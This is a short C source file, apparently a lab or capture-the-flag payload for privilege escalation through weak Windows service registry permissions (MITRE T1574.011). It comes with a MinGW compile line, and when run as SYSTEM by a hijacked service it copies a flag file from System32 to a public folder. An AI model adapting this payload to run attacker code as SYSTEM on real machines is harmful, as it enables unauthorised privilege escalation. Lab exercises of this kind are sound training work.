/*
 * T1574.011 Payload – compile as payload.exe
 * When run as SYSTEM via service, copies the flag.
 * Compile (MinGW): x86_64-w64-mingw32-gcc payload_source.c -o payload.exe
 */
#include <windows.h>
int main(void) {
    CopyFileA("C:\\Windows\\System32\\flag_T1574_011.txt",
              "C:\\Users\\Public\\flag.txt", FALSE);
    return 0;
}
